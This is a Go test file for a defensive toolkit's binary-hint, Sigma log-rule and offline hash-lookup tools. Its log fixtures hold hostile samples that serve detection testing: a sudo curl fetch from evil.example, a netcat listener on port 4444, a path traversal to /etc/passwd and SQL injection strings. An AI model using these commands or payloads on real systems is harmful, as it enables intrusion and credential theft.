package tools

// Test M-E batch 2: decompile_hint, sigma_check, hash_lookup
// (PLAN/10 §2.2 & §2.4). Semua tool READ-ONLY; fixture sintetis.
// Fokus test: deteksi benar per kelas rule/keluarga, kejujuran hasil
// negatif, caps + overflow, dan determinisme (urutan keluarga/rule/
// sampel stabil antar run — gaya determinism_test.go).

import (
	"crypto/md5"
	"crypto/sha1"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"os"
	"strings"
	"testing"

	"agent1337/internal/registry"
)

// me2Run jalankan tool dengan workdir eksplisit supaya artifact bisa
// dibaca dan dibandingkan antar run.
func me2Run(t *testing.T, tool *registry.Tool, params map[string]any, dir string) registry.Output {
	t.Helper()
	out, err := tool.Run(testCtx(), registry.Input{Params: params, Workdir: dir}, nopEmitter{})
	if err != nil {
		t.Fatalf("run %s: %v", tool.Name, err)
	}
	return out
}

// me2Artifact baca artifact JSON dari workdir sebagai string.
func me2Artifact(t *testing.T, dir, name string) string {
	t.Helper()
	b, err := os.ReadFile(dir + "/" + name)
	if err != nil {
		t.Fatalf("read %s: %v", name, err)
	}
	return string(b)
}

// ---------------------------------------------------------------------------
// decompile_hint
// ---------------------------------------------------------------------------

// TestDecompileHintDetectsGoFamily: marker Go (go1., go.buildid,
// runtime., .gopclntab) menghasilkan SATU keluarga Go + hint .gopclntab.
func TestDecompileHintDetectsGoFamily(t *testing.T) {
	content := []byte("\x7fELF fake binary\ngo.buildid = abc/def\ngo1.22.1 compiled\nruntime.morestack call\nsection .gopclntab here\n")
	p := writeSample(t, "app.bin", content)
	dir := t.TempDir()
	out := me2Run(t, DecompileHint(), map[string]any{"sample": p}, dir)

	if got := out.Summary.Counters["families_detected"]; got != 1 {
		t.Errorf("families_detected = %d, ingin 1", got)
	}
	if got := out.Summary.Counters["markers_total"]; got != 4 {
		t.Errorf("markers_total = %d, ingin 4 (go1., go.buildid, runtime., .gopclntab)", got)
	}
	rep := me2Artifact(t, dir, "decompile_hint.json")
	for _, want := range []string{".gopclntab", "go.buildid", "go1.", "runtime.", "objdump", "redress"} {
		if !strings.Contains(rep, want) {
			t.Errorf("artifact tidak memuat %q", want)
		}
	}

	// Baris hasil: satu baris state "Go", target = nama file.
	ev := &recordEmitter{}
	if _, err := DecompileHint().Run(testCtx(), registry.Input{
		Params: map[string]any{"sample": p}, Workdir: t.TempDir(),
	}, ev); err != nil {
		t.Fatalf("run: %v", err)
	}
	if len(ev.rows) != 1 || ev.rows[0].State != "Go" || ev.rows[0].Target != "app.bin" {
		t.Fatalf("rows = %+v, ingin 1 baris state Go target app.bin", ev.rows)
	}
	if !strings.Contains(ev.rows[0].Detail, "hint: symbols recoverable via .gopclntab") {
		t.Errorf("detail tanpa hint gopclntab: %q", ev.rows[0].Detail)
	}
}

// TestDecompileHintFamiliesSortedEvidenceSorted: sampel multi-keluarga —
// output terurut by name (.NET < Go < Rust) dan bukti terurut dalam
// keluarga (total order string).
func TestDecompileHintFamiliesSortedEvidenceSorted(t *testing.T) {
	content := []byte("rust_begin_unwind\nfrom cargo/registry path\nBSJB metadata\nimport mscoree.dll\ngo1.20.5 toolchain\n")
	p := writeSample(t, "mixed.bin", content)
	dir := t.TempDir()
	out := me2Run(t, DecompileHint(), map[string]any{"sample": p}, dir)

	if got := out.Summary.Counters["families_detected"]; got != 3 {
		t.Errorf("families_detected = %d, ingin 3 (.NET, Go, Rust)", got)
	}
	if got := out.Summary.Counters["markers_total"]; got != 5 {
		t.Errorf("markers_total = %d, ingin 5", got)
	}

	var doc struct {
		Families []hintHit `json:"families"`
	}
	if err := json.Unmarshal([]byte(me2Artifact(t, dir, "decompile_hint.json")), &doc); err != nil {
		t.Fatalf("unmarshal decompile_hint.json: %v", err)
	}
	wantFamilies := []string{".NET", "Go", "Rust"}
	if len(doc.Families) != len(wantFamilies) {
		t.Fatalf("families = %d, ingin %d", len(doc.Families), len(wantFamilies))
	}
	for i, want := range wantFamilies {
		if doc.Families[i].Family != want {
			t.Errorf("families[%d] = %q, ingin %q (urut by name)", i, doc.Families[i].Family, want)
		}
	}
	wantEvidence := [][]string{
		{"BSJB", "mscoree"},                     // .NET, terurut
		{"go1."},                                // Go
		{"cargo/registry", "rust_begin_unwind"}, // Rust, terurut
	}
	for i, want := range wantEvidence {
		if strings.Join(doc.Families[i].Evidence, "|") != strings.Join(want, "|") {
			t.Errorf("evidence %s = %v, ingin %v", doc.Families[i].Family, doc.Families[i].Evidence, want)
		}
	}

	// Baris hasil mengikuti urutan keluarga yang sama.
	ev := &recordEmitter{}
	if _, err := DecompileHint().Run(testCtx(), registry.Input{
		Params: map[string]any{"sample": p}, Workdir: t.TempDir(),
	}, ev); err != nil {
		t.Fatalf("run: %v", err)
	}
	if len(ev.rows) != 3 {
		t.Fatalf("rows = %d, ingin 3", len(ev.rows))
	}
	for i, want := range wantFamilies {
		if ev.rows[i].State != want {
			t.Errorf("rows[%d].State = %q, ingin %q", i, ev.rows[i].State, want)
		}
	}
}

// TestDecompileHintUnknownCompilerIsHonest: sampel tanpa marker →
// families 0, verdict row "unknown_compiler", note kejujuran.
func TestDecompileHintUnknownCompilerIsHonest(t *testing.T) {
	p := writeSample(t, "plain.txt", []byte("just some plain text with no compiler fingerprint here\n"))
	dir := t.TempDir()
	out := me2Run(t, DecompileHint(), map[string]any{"sample": p}, dir)

	if got := out.Summary.Counters["families_detected"]; got != 0 {
		t.Errorf("families_detected = %d, ingin 0", got)
	}
	if got := out.Summary.Counters["markers_total"]; got != 0 {
		t.Errorf("markers_total = %d, ingin 0", got)
	}
	rep := me2Artifact(t, dir, "decompile_hint.json")
	if !strings.Contains(rep, `"unknownCompiler": true`) {
		t.Errorf("artifact tanpa unknownCompiler=true: %s", rep)
	}
	if !strings.Contains(strings.Join(out.Summary.Notes, "\n"), "tidak ada keluarga compiler/runtime terdeteksi") {
		t.Errorf("notes tanpa kejujuran unknown: %v", out.Summary.Notes)
	}

	ev := &recordEmitter{}
	if _, err := DecompileHint().Run(testCtx(), registry.Input{
		Params: map[string]any{"sample": p}, Workdir: t.TempDir(),
	}, ev); err != nil {
		t.Fatalf("run: %v", err)
	}
	if len(ev.rows) != 1 || ev.rows[0].State != "unknown_compiler" {
		t.Fatalf("rows = %+v, ingin 1 verdict unknown_compiler", ev.rows)
	}
}

// TestDecompileHintCapsAt8MB: marker SETELAH batas 8MB tidak boleh
// terdeteksi; pemotongan dilaporkan jujur di artifact.
func TestDecompileHintCapsAt8MB(t *testing.T) {
	body := strings.Repeat("A", HintMaxBytes) + "go1.99.0 marker beyond cap"
	p := writeSample(t, "big.bin", []byte(body))
	dir := t.TempDir()
	out := me2Run(t, DecompileHint(), map[string]any{"sample": p}, dir)

	if got := out.Summary.Counters["families_detected"]; got != 0 {
		t.Errorf("families_detected = %d, ingin 0 (marker di luar cap)", got)
	}
	var doc struct {
		FileBytes     int64 `json:"fileBytes"`
		AnalyzedBytes int64 `json:"analyzedBytes"`
		Truncated     bool  `json:"truncated"`
	}
	if err := json.Unmarshal([]byte(me2Artifact(t, dir, "decompile_hint.json")), &doc); err != nil {
		t.Fatalf("unmarshal: %v", err)
	}
	if doc.AnalyzedBytes != HintMaxBytes {
		t.Errorf("analyzedBytes = %d, ingin %d", doc.AnalyzedBytes, int64(HintMaxBytes))
	}
	if doc.FileBytes != int64(len(body)) || !doc.Truncated {
		t.Errorf("fileBytes = %d truncated = %v, ingin %d true", doc.FileBytes, doc.Truncated, len(body))
	}
}

// TestCapEvidenceTruncatesWithOverflow: helper bukti terpotong dengan
// hitungan sisa — cap baris hasil per keluarga bekerja.
func TestCapEvidenceTruncatesWithOverflow(t *testing.T) {
	ev := []string{"a", "b", "c", "d", "e", "f", "g"}
	shown, over := capEvidence(ev, HintMaxEvidence)
	if len(shown) != HintMaxEvidence || shown[0] != "a" || over != 2 {
		t.Errorf("capEvidence(7, %d) = %v (over %d), ingin 5 entri over 2", HintMaxEvidence, shown, over)
	}
	shown, over = capEvidence(ev[:3], HintMaxEvidence)
	if len(shown) != 3 || over != 0 {
		t.Errorf("capEvidence(3, %d) = %v (over %d), ingin 3 entri over 0", HintMaxEvidence, shown, over)
	}
}

// ---------------------------------------------------------------------------
// sigma_check
// ---------------------------------------------------------------------------

// TestSigmaCheckEmbeddedRuleCount: rule set embedded 8-12 rule, tiap rule
// lengkap (id, title, level valid, logsource, selection atau agregasi).
func TestSigmaCheckEmbeddedRuleCount(t *testing.T) {
	n := len(sigmaRules)
	if n < 8 || n > 12 {
		t.Errorf("sigmaRules = %d rule, ingin 8-12", n)
	}
	validLevel := map[string]bool{"low": true, "medium": true, "high": true, "critical": true}
	ids := map[string]bool{}
	for _, r := range sigmaRules {
		if r.ID == "" || r.Title == "" || !validLevel[r.Level] || r.Logsource == "" {
			t.Errorf("rule tidak lengkap: %+v", r)
		}
		if ids[r.ID] {
			t.Errorf("rule id duplikat: %s", r.ID)
		}
		ids[r.ID] = true
		if r.Aggregation == "" && len(r.Selections) == 0 {
			t.Errorf("rule %s tanpa selection dan tanpa agregasi", r.ID)
		}
	}
}

// TestSigmaCheckAuthRules: brute force per user (>=5), failed password,
// invalid user, dan root login accepted — kelas auth lengkap.
func TestSigmaCheckAuthRules(t *testing.T) {
	lines := []string{
		"Oct  3 12:00:01 srv sshd[900]: Failed password for alice from 203.0.113.5 port 40001 ssh2",
		"Oct  3 12:00:02 srv sshd[900]: Failed password for alice from 203.0.113.5 port 40002 ssh2",
		"Oct  3 12:00:03 srv sshd[900]: Failed password for alice from 203.0.113.5 port 40003 ssh2",
		"Oct  3 12:00:04 srv sshd[900]: Failed password for alice from 203.0.113.5 port 40004 ssh2",
		"Oct  3 12:00:05 srv sshd[900]: Failed password for alice from 203.0.113.5 port 40005 ssh2",
		"Oct  3 12:00:06 srv sshd[900]: Failed password for alice from 203.0.113.5 port 40006 ssh2",
		"Oct  3 12:01:00 srv sshd[901]: Invalid user oracle from 198.51.100.4 port 51000",
		"Oct  3 12:02:00 srv sshd[902]: Accepted password for root from 203.0.113.9 port 52000 ssh2",
	}
	p := writeSample(t, "auth.log", []byte(strings.Join(lines, "\n")+"\n"))
	dir := t.TempDir()
	out := me2Run(t, SigmaCheck(), map[string]any{"events": p}, dir)

	if got := out.Summary.Counters["events_total"]; got != int64(len(lines)) {
		t.Errorf("events_total = %d, ingin %d", got, len(lines))
	}
	if got := out.Summary.Counters["rules_matched"]; got != 4 {
		t.Errorf("rules_matched = %d, ingin 4 (001..004)", got)
	}
	// hits: bruteforce 1 user + failed 6 + invalid 1 + root 1 = 9.
	if got := out.Summary.Counters["hits_total"]; got != 9 {
		t.Errorf("hits_total = %d, ingin 9", got)
	}

	var doc struct {
		Matches []sigmaMatch `json:"matches"`
	}
	if err := json.Unmarshal([]byte(me2Artifact(t, dir, "sigma_check.json")), &doc); err != nil {
		t.Fatalf("unmarshal sigma_check.json: %v", err)
	}
	// Urutan matches = urutan deklarasi rule.
	for i, want := range []string{"SIGMA-001", "SIGMA-002", "SIGMA-003", "SIGMA-004"} {
		if doc.Matches[i].ID != want {
			t.Errorf("matches[%d].ID = %q, ingin %q", i, doc.Matches[i].ID, want)
		}
	}
	if doc.Matches[0].Hits != 1 || len(doc.Matches[0].Subjects) != 1 ||
		doc.Matches[0].Subjects[0] != "alice (6)" {
		t.Errorf("bruteforce = %+v, ingin 1 subjek alice (6)", doc.Matches[0])
	}
	if doc.Matches[1].Hits != 6 {
		t.Errorf("SIGMA-002 hits = %d, ingin 6", doc.Matches[1].Hits)
	}
	if doc.Matches[3].Hits != 1 || len(doc.Matches[3].Samples) != 1 ||
		doc.Matches[3].Samples[0] != lines[7] {
		t.Errorf("SIGMA-004 = %+v, ingin 1 hit dengan sampel baris root login", doc.Matches[3])
	}
}

// TestSigmaCheckWebRules: path traversal, SQL injection marker, dan
// scanning 404 (agregasi per IP, ambang 100+).
func TestSigmaCheckWebRules(t *testing.T) {
	lines := []string{
		`10.0.0.5 - - [03/Oct/2026:12:00:00 +0000] "GET /../../etc/passwd HTTP/1.1" 200 32`,
		`10.0.0.6 - - [03/Oct/2026:12:00:01 +0000] "GET /items.php?id=1 UNION SELECT password FROM users HTTP/1.1" 200 512`,
		`10.0.0.6 - - [03/Oct/2026:12:00:02 +0000] "GET /search?q=1%27+OR+1%3D1 HTTP/1.1" 200 128`,
	}
	for i := 0; i < 120; i++ {
		lines = append(lines, fmt.Sprintf(
			`198.51.100.7 - - [03/Oct/2026:12:01:%02d +0000] "GET /wp-content/plugins/x%d HTTP/1.1" 404 0`, i%60, i))
	}
	p := writeSample(t, "access.log", []byte(strings.Join(lines, "\n")+"\n"))
	dir := t.TempDir()
	out := me2Run(t, SigmaCheck(), map[string]any{"events": p}, dir)

	if got := out.Summary.Counters["events_total"]; got != int64(len(lines)) {
		t.Errorf("events_total = %d, ingin %d", got, len(lines))
	}
	if got := out.Summary.Counters["rules_matched"]; got != 3 {
		t.Errorf("rules_matched = %d, ingin 3 (005..007)", got)
	}
	// hits: traversal 1 + sqli 2 + scan 1 IP = 4.
	if got := out.Summary.Counters["hits_total"]; got != 4 {
		t.Errorf("hits_total = %d, ingin 4", got)
	}

	var doc struct {
		Matches []sigmaMatch `json:"matches"`
	}
	if err := json.Unmarshal([]byte(me2Artifact(t, dir, "sigma_check.json")), &doc); err != nil {
		t.Fatalf("unmarshal sigma_check.json: %v", err)
	}
	if len(doc.Matches) != 3 {
		t.Fatalf("matches = %d, ingin 3", len(doc.Matches))
	}
	if doc.Matches[0].ID != "SIGMA-005" || doc.Matches[0].Hits != 1 {
		t.Errorf("matches[0] = %+v, ingin SIGMA-005 x1", doc.Matches[0])
	}
	if doc.Matches[1].ID != "SIGMA-006" || doc.Matches[1].Hits != 2 {
		t.Errorf("matches[1] = %+v, ingin SIGMA-006 x2", doc.Matches[1])
	}
	if doc.Matches[2].ID != "SIGMA-007" || doc.Matches[2].Hits != 1 ||
		len(doc.Matches[2].Subjects) != 1 || doc.Matches[2].Subjects[0] != "198.51.100.7 (120)" {
		t.Errorf("matches[2] = %+v, ingin SIGMA-007 dengan subjek 198.51.100.7 (120)", doc.Matches[2])
	}
}

// TestSigmaCheckSyslogRules: sudo COMMAND=, useradd, netcat " nc ".
func TestSigmaCheckSyslogRules(t *testing.T) {
	lines := []string{
		"Oct  3 12:30:00 srv sudo:   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/curl http://evil.example/x.sh",
		"Oct  3 12:40:00 srv useradd[1200]: new user: name=svcbackup, UID=1002, GID=1002, home=/home/svcbackup, shell=/bin/bash",
		"Oct  3 12:50:00 srv auditd: nc -lvp 4444 spawned by www-data",
	}
	p := writeSample(t, "syslog.log", []byte(strings.Join(lines, "\n")+"\n"))
	dir := t.TempDir()
	out := me2Run(t, SigmaCheck(), map[string]any{"events": p}, dir)

	if got := out.Summary.Counters["rules_matched"]; got != 3 {
		t.Errorf("rules_matched = %d, ingin 3 (008..010)", got)
	}
	if got := out.Summary.Counters["hits_total"]; got != 3 {
		t.Errorf("hits_total = %d, ingin 3", got)
	}
	var doc struct {
		Matches []sigmaMatch `json:"matches"`
	}
	if err := json.Unmarshal([]byte(me2Artifact(t, dir, "sigma_check.json")), &doc); err != nil {
		t.Fatalf("unmarshal sigma_check.json: %v", err)
	}
	for i, want := range []string{"SIGMA-008", "SIGMA-009", "SIGMA-010"} {
		if doc.Matches[i].ID != want || doc.Matches[i].Hits != 1 {
			t.Errorf("matches[%d] = %+v, ingin %s x1", i, doc.Matches[i], want)
		}
	}
}

// TestSigmaCheckCleanLogNoHits: log bersih → nol rule kena, dinyatakan
// jujur (bukan false positive).
func TestSigmaCheckCleanLogNoHits(t *testing.T) {
	lines := []string{
		"Oct  3 09:00:00 srv sshd[800]: Accepted password for alice from 192.0.2.10 port 55000 ssh2",
		"Oct  3 09:01:00 srv cron[300]: (root) CMD (run-parts /etc/cron.hourly)",
		`192.0.2.10 - - [03/Oct/2026:09:02:00 +0000] "GET /index.html HTTP/1.1" 200 512`,
		"Oct  3 09:03:00 srv systemd[1]: Started Daily apt download activities.",
	}
	p := writeSample(t, "clean.log", []byte(strings.Join(lines, "\n")+"\n"))
	dir := t.TempDir()
	out := me2Run(t, SigmaCheck(), map[string]any{"events": p}, dir)

	if got := out.Summary.Counters["rules_matched"]; got != 0 {
		t.Errorf("rules_matched = %d, ingin 0", got)
	}
	if got := out.Summary.Counters["hits_total"]; got != 0 {
		t.Errorf("hits_total = %d, ingin 0", got)
	}
	if !strings.Contains(strings.Join(out.Summary.Notes, "\n"), "tidak ada rule yang cocok") {
		t.Errorf("notes tanpa catatan tidak-ada-kecocokan: %v", out.Summary.Notes)
	}
	ev := &recordEmitter{}
	if _, err := SigmaCheck().Run(testCtx(), registry.Input{
		Params: map[string]any{"events": p}, Workdir: t.TempDir(),
	}, ev); err != nil {
		t.Fatalf("run: %v", err)
	}
	if len(ev.rows) != 0 {
		t.Errorf("rows = %+v, ingin kosong", ev.rows)
	}
}

// TestSigmaCheckSamplesFirstNByLineNumber: rule dengan 8 kejadian harus
// menyimpan 5 sampel PERTAMA sesuai nomor baris (kuota first-N).
func TestSigmaCheckSamplesFirstNByLineNumber(t *testing.T) {
	var lines []string
	for i := 1; i <= 8; i++ {
		lines = append(lines, fmt.Sprintf(
			"Oct  3 12:00:%02d srv sshd[900]: Failed password for user%d from 203.0.113.5 port 400%02d ssh2", i, i, i))
	}
	p := writeSample(t, "many.log", []byte(strings.Join(lines, "\n")+"\n"))
	dir := t.TempDir()
	out := me2Run(t, SigmaCheck(), map[string]any{"events": p}, dir)

	// Delapan user berbeda, masing-masing 1 kegagalan → tidak ada brute
	// force (ambang 5); hanya SIGMA-002 yang kena, 8 kali.
	if got := out.Summary.Counters["rules_matched"]; got != 1 {
		t.Errorf("rules_matched = %d, ingin 1", got)
	}
	if got := out.Summary.Counters["hits_total"]; got != 8 {
		t.Errorf("hits_total = %d, ingin 8", got)
	}
	var doc struct {
		Matches []sigmaMatch `json:"matches"`
	}
	if err := json.Unmarshal([]byte(me2Artifact(t, dir, "sigma_check.json")), &doc); err != nil {
		t.Fatalf("unmarshal sigma_check.json: %v", err)
	}
	if len(doc.Matches) != 1 || doc.Matches[0].ID != "SIGMA-002" || doc.Matches[0].Hits != 8 {
		t.Fatalf("matches = %+v, ingin SIGMA-002 x8", doc.Matches)
	}
	if len(doc.Matches[0].Samples) != SigmaMaxSamplesPerRule {
		t.Fatalf("samples = %d, ingin %d", len(doc.Matches[0].Samples), SigmaMaxSamplesPerRule)
	}
	for i := 0; i < SigmaMaxSamplesPerRule; i++ {
		if doc.Matches[0].Samples[i] != lines[i] {
			t.Errorf("samples[%d] bukan baris ke-%d (first-N by line number)", i, i)
		}
	}
}

// TestSigmaCheckDeterministicAcrossRuns: fixture gabungan (auth + web +
// syslog, dua rule agregasi) — artifact harus identik byte-per-byte
// antar run (iterasi map subjek tidak boleh bocor ke output).
func TestSigmaCheckDeterministicAcrossRuns(t *testing.T) {
	lines := []string{
		"Oct  3 12:00:01 srv sshd[900]: Failed password for alice from 203.0.113.5 port 40001 ssh2",
		"Oct  3 12:00:02 srv sshd[900]: Failed password for alice from 203.0.113.5 port 40002 ssh2",
		"Oct  3 12:00:03 srv sshd[900]: Failed password for alice from 203.0.113.5 port 40003 ssh2",
		"Oct  3 12:00:04 srv sshd[900]: Failed password for alice from 203.0.113.5 port 40004 ssh2",
		"Oct  3 12:00:05 srv sshd[900]: Failed password for alice from 203.0.113.5 port 40005 ssh2",
		"Oct  3 12:00:06 srv sshd[900]: Failed password for bob from 203.0.113.5 port 40006 ssh2",
		"Oct  3 12:00:07 srv sshd[900]: Failed password for bob from 203.0.113.5 port 40007 ssh2",
		"Oct  3 12:00:08 srv sshd[900]: Failed password for bob from 203.0.113.5 port 40008 ssh2",
		"Oct  3 12:00:09 srv sshd[900]: Failed password for bob from 203.0.113.5 port 40009 ssh2",
		"Oct  3 12:00:10 srv sshd[900]: Failed password for bob from 203.0.113.5 port 40010 ssh2",
		`10.0.0.6 - - [03/Oct/2026:12:01:00 +0000] "GET /a?id=1 UNION SELECT ALL HTTP/1.1" 200 10`,
		"Oct  3 12:30:00 srv sudo:   alice : TTY=pts/0 ; PWD=/x ; USER=root ; COMMAND=/bin/id",
		"Oct  3 12:50:00 srv auditd: nc -lvp 4444 spawned",
	}
	for i := 0; i < 110; i++ {
		lines = append(lines, fmt.Sprintf(
			`198.51.100.7 - - [03/Oct/2026:12:02:%02d +0000] "GET /p%d HTTP/1.1" 404 0`, i%60, i))
	}
	p := writeSample(t, "mixed.log", []byte(strings.Join(lines, "\n")+"\n"))

	first := ""
	for run := 0; run < 12; run++ {
		dir := t.TempDir()
		me2Run(t, SigmaCheck(), map[string]any{"events": p}, dir)
		raw := me2Artifact(t, dir, "sigma_check.json")
		if run == 0 {
			first = raw
			continue
		}
		if raw != first {
			t.Fatalf("run %d: sigma_check.json berbeda dari run 0\nrun 0: %s\nrun %d: %s",
				run, first, run, raw)
		}
	}
	// Sekalian: bruteforce dua subjek (alice, bob) terurut nama.
	var doc struct {
		Matches []sigmaMatch `json:"matches"`
	}
	if err := json.Unmarshal([]byte(first), &doc); err != nil {
		t.Fatalf("unmarshal: %v", err)
	}
	if len(doc.Matches) == 0 || doc.Matches[0].ID != "SIGMA-001" {
		t.Fatalf("matches[0] = %+v, ingin SIGMA-001", doc.Matches)
	}
	if strings.Join(doc.Matches[0].Subjects, "|") != "alice (5)|bob (5)" {
		t.Errorf("subjects bruteforce = %v, ingin [alice (5) bob (5)] terurut nama", doc.Matches[0].Subjects)
	}
}

// ---------------------------------------------------------------------------
// hash_lookup
// ---------------------------------------------------------------------------

// TestHashLookupComputesAndMatchesList: ketiga hash dihitung benar,
// list dicampur (komentar, kosong, uppercase, spasi, non-hex, panjang
// salah) → 3 entri valid, 3 skipped, 3 kecocokan, urutan baris tetap.
func TestHashLookupComputesAndMatchesList(t *testing.T) {
	content := []byte("hash-lookup fixture payload\n")
	m5 := md5.Sum(content)
	s1 := sha1.Sum(content)
	s256 := sha256.Sum256(content)
	wantMD5 := hex.EncodeToString(m5[:])
	wantSHA1 := hex.EncodeToString(s1[:])
	wantSHA256 := hex.EncodeToString(s256[:])
	p := writeSample(t, "payload.bin", content)

	list := strings.Join([]string{
		"# daftar hash referensi",
		"",
		"  " + strings.ToUpper(wantMD5) + "  ", // uppercase + spasi → tetap match
		wantSHA1,
		wantSHA256,
		"bukan-hash",            // bukan hex
		"abc",                   // salah panjang
		strings.Repeat("z", 32), // 32 char tapi bukan hex
	}, "\n")
	lp := writeSample(t, "hashes.txt", []byte(list+"\n"))

	dir := t.TempDir()
	out := me2Run(t, HashLookup(), map[string]any{"sample": p, "list": lp}, dir)

	if got := out.Summary.Counters["list_entries"]; got != 3 {
		t.Errorf("list_entries = %d, ingin 3", got)
	}
	if got := out.Summary.Counters["matches"]; got != 3 {
		t.Errorf("matches = %d, ingin 3 (md5+sha1+sha256)", got)
	}

	var doc hashLookupReport
	if err := json.Unmarshal([]byte(me2Artifact(t, dir, "hash_lookup.json")), &doc); err != nil {
		t.Fatalf("unmarshal hash_lookup.json: %v", err)
	}
	if doc.MD5 != wantMD5 || doc.SHA1 != wantSHA1 || doc.SHA256 != wantSHA256 {
		t.Errorf("hash artifact = %s/%s/%s, ingin %s/%s/%s",
			doc.MD5, doc.SHA1, doc.SHA256, wantMD5, wantSHA1, wantSHA256)
	}
	if !doc.List.Provided || doc.List.Entries != 3 || doc.List.Skipped != 3 {
		t.Errorf("list info = %+v, ingin provided, 3 entri, 3 skipped", doc.List)
	}
	if strings.Join(doc.Matches, ",") != "md5,sha1,sha256" {
		t.Errorf("matches = %v, ingin [md5 sha1 sha256] urutan tetap", doc.Matches)
	}

	// Baris hasil: satu per algo (detail = hex penuh) + satu per match,
	// urutan tetap md5 → sha1 → sha256.
	ev := &recordEmitter{}
	if _, err := HashLookup().Run(testCtx(), registry.Input{
		Params: map[string]any{"sample": p, "list": lp}, Workdir: t.TempDir(),
	}, ev); err != nil {
		t.Fatalf("run: %v", err)
	}
	wantStates := []string{"md5", "sha1", "sha256", "match:md5", "match:sha1", "match:sha256"}
	if len(ev.rows) != len(wantStates) {
		t.Fatalf("rows = %d, ingin %d", len(ev.rows), len(wantStates))
	}
	for i, want := range wantStates {
		if ev.rows[i].State != want {
			t.Errorf("rows[%d].State = %q, ingin %q", i, ev.rows[i].State, want)
		}
	}
	if ev.rows[0].Detail != wantMD5 || ev.rows[2].Detail != wantSHA256 {
		t.Errorf("detail hash tidak penuh: %q / %q", ev.rows[0].Detail, ev.rows[2].Detail)
	}
}

// TestHashLookupWithoutList: tanpa list → hash tetap dihitung,
// list_entries=0, matches=0, note offline + no-list muncul.
func TestHashLookupWithoutList(t *testing.T) {
	content := []byte("no list attached")
	p := writeSample(t, "b.bin", content)
	dir := t.TempDir()
	out := me2Run(t, HashLookup(), map[string]any{"sample": p}, dir)

	if got := out.Summary.Counters["list_entries"]; got != 0 {
		t.Errorf("list_entries = %d, ingin 0", got)
	}
	if got := out.Summary.Counters["matches"]; got != 0 {
		t.Errorf("matches = %d, ingin 0", got)
	}
	notes := strings.Join(out.Summary.Notes, "\n")
	if !strings.Contains(notes, "offline only — no external lookup performed") {
		t.Errorf("notes tanpa pernyataan offline: %v", out.Summary.Notes)
	}
	if !strings.Contains(notes, "no list provided — hashes computed for manual/reference use") {
		t.Errorf("notes tanpa catatan no-list: %v", out.Summary.Notes)
	}
	var doc hashLookupReport
	if err := json.Unmarshal([]byte(me2Artifact(t, dir, "hash_lookup.json")), &doc); err != nil {
		t.Fatalf("unmarshal: %v", err)
	}
	if doc.List.Provided || doc.MD5 == "" || doc.SHA1 == "" || doc.SHA256 == "" {
		t.Errorf("report = %+v, ingin list kosong + 3 hash terisi", doc)
	}
	ev := &recordEmitter{}
	if _, err := HashLookup().Run(testCtx(), registry.Input{
		Params: map[string]any{"sample": p}, Workdir: t.TempDir(),
	}, ev); err != nil {
		t.Fatalf("run: %v", err)
	}
	if len(ev.rows) != 3 {
		t.Errorf("rows = %d, ingin 3 (tanpa baris match)", len(ev.rows))
	}
}

// TestClassifyHashLen: deteksi algo dari panjang + validasi hex.
func TestClassifyHashLen(t *testing.T) {
	cases := map[int]string{32: "md5", 40: "sha1", 64: "sha256"}
	for n, want := range cases {
		if got := classifyHashLen(strings.Repeat("a", n)); got != want {
			t.Errorf("classifyHashLen(len %d) = %q, ingin %q", n, got, want)
		}
	}
	for _, n := range []int{0, 31, 33, 39, 41, 63, 65} {
		if got := classifyHashLen(strings.Repeat("a", n)); got != "" {
			t.Errorf("classifyHashLen(len %d) = %q, ingin \"\"", n, got)
		}
	}
	if !isHexLower("0123456789abcdef") {
		t.Error("isHexLower(hex kecil) = false, ingin true")
	}
	if isHexLower("0123456789ABCDEF") || isHexLower("g") || isHexLower("") {
		t.Error("isHexLower menerima input tidak valid")
	}
}

// TestHashLookupDeterministicAcrossRuns: artifact identik byte-per-byte
// antar run (list + match, tanpa iterasi map di output).
func TestHashLookupDeterministicAcrossRuns(t *testing.T) {
	content := []byte("deterministic hash payload")
	m5 := md5.Sum(content)
	s256 := sha256.Sum256(content)
	p := writeSample(t, "c.bin", content)
	lp := writeSample(t, "l.txt", []byte(
		"# comment\n\n"+hex.EncodeToString(m5[:])+"\n"+strings.ToUpper(hex.EncodeToString(s256[:]))+"\nnothash\n"))

	first := ""
	for run := 0; run < 12; run++ {
		dir := t.TempDir()
		out := me2Run(t, HashLookup(), map[string]any{"sample": p, "list": lp}, dir)
		if out.Summary.Counters["matches"] != 2 {
			t.Fatalf("run %d: matches = %d, ingin 2 (md5 + sha256)", run, out.Summary.Counters["matches"])
		}
		raw := me2Artifact(t, dir, "hash_lookup.json")
		if run == 0 {
			first = raw
			continue
		}
		if raw != first {
			t.Fatalf("run %d: hash_lookup.json berbeda dari run 0", run)
		}
	}
}
